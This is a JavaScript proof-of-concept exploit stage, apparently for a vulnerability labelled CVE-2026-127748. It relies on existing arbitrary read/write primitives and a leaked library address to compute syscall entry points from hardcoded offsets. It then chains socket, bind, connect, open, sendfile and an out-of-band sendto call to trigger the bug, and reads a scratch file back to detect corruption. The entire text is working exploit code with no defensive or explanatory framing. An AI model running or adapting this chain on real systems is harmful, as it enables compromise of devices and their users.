// CVE-2026-127748 attempt with working TCP and a real scratch file.
// bind 127.0.0.1:0 -> listen -> getsockname -> connect.
// file: /system_tmp first, /user/home fallback; first success takes fd 9.
// sendfile(9 -> 8, 1000) then send(MSG_OOB) then filler, then read back fd 9.
function poc_run() {
  const lkbase = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => lkbase + rva;
  const fill = (p, n, seed) => { for (let i = 0; i < n; i++) write8(p + i, (i + seed) & 0xff); };
  const str = (s) => {
    const p = malloc(s.length + 1);
    for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff);
    write8(p + s.length, 0);
    return p;
  };

  const SIZE = 0x2000;
  const pattern = malloc(SIZE); fill(pattern, SIZE, 0x41);
  const before = malloc(0x1000);
  const after = malloc(0x1000);
  const saBind = malloc(16);
  write8(saBind + 0, 16); write8(saBind + 1, 2);
  write8(saBind + 2, 0); write8(saBind + 3, 0);
  write32(saBind + 4, 0x0100007f);
  const saOut = malloc(16);
  for (let i = 0; i < 16; i++) write8(saOut + i, 0);
  const salen = malloc(4); write32(salen, 16);
  const oob = malloc(1); write8(oob, 0x41);
  const filler = malloc(0x100); fill(filler, 0x100, 0x42);
  const sbytes = malloc(8); write32(sbytes, 0); write32(sbytes + 4, 0);
  const ts = malloc(16); write64(ts, 0); write64(ts + 8, 100000000);

  const socket      = S(0x1bb10); // 97
  const bind        = S(0x1d210); // 104
  const listen      = S(0x1b710); // 106
  const getsockname = S(0x1d3f0); // 32
  const connect     = S(0x1cbe0); // 98
  const open        = S(0x1bed0); // 5
  const read        = S(0x1b8d0); // 3
  const write       = S(0x1b830); // 4
  const lseek       = S(0x1cf50); // 478
  const ftruncate   = S(0x1b9f0); // 480
  const sendto      = S(0x1d970); // 133
  const sendfile    = S(0x1da50); // 393
  const nanosleep   = S(0x1d150); // 240

  globalThis.PROBE_OUTPUTS = [
    { tag: 'before', addr: before, length: 64 },
    { tag: 'after0', addr: after, length: 64 },
    { tag: 'after1', addr: after + 0x3c0, length: 64 },
    { tag: 'after2', addr: after + 0x3e0, length: 64 },
    { tag: 'after3', addr: after + 0x3e8, length: 64 },
    { tag: 'sbytes', addr: sbytes, length: 8 },
  ];

  return [
    { address: socket, args: [2, 1, 0], tag: 'socket_srv' },
    { address: bind, args: [5, saBind, 16], tag: 'bind0' },
    { address: listen, args: [5, 1], tag: 'listen' },
    { address: getsockname, args: [5, saOut, salen], tag: 'getsockname' },
    { address: socket, args: [2, 1, 0], tag: 'socket_cli' },
    { address: connect, args: [8, saOut, 16], tag: 'connect' },
    { address: open, args: [str('/system_tmp/glbrk54.bin'), 0x602, 0x180], tag: 'open_systmp' },
    { address: open, args: [str('/user/home/glbrk54.bin'), 0x602, 0x180], tag: 'open_home' },
    { address: ftruncate, args: [9, SIZE], tag: 'ftruncate' },
    { address: write, args: [9, pattern, SIZE], tag: 'write_pat' },
    { address: lseek, args: [9, 0, 0], tag: 'lseek0' },
    { address: read, args: [9, before, 0x1000], tag: 'read_before' },
    { address: sendfile, args: [9, 8, 0, 1000, 0, sbytes], stack_args: [0], tag: 'sendfile' },
    { address: sendto, args: [8, oob, 1, 1, 0, 0], tag: 'send_oob' },
    { address: sendto, args: [8, filler, 0x100, 0, 0, 0], tag: 'send_fill' },
    { address: nanosleep, args: [ts, 0], tag: 'sleep_100ms' },
    { address: lseek, args: [9, 0, 0], tag: 'lseek1' },
    { address: read, args: [9, after, 0x1000], tag: 'read_after' },
  ];
}
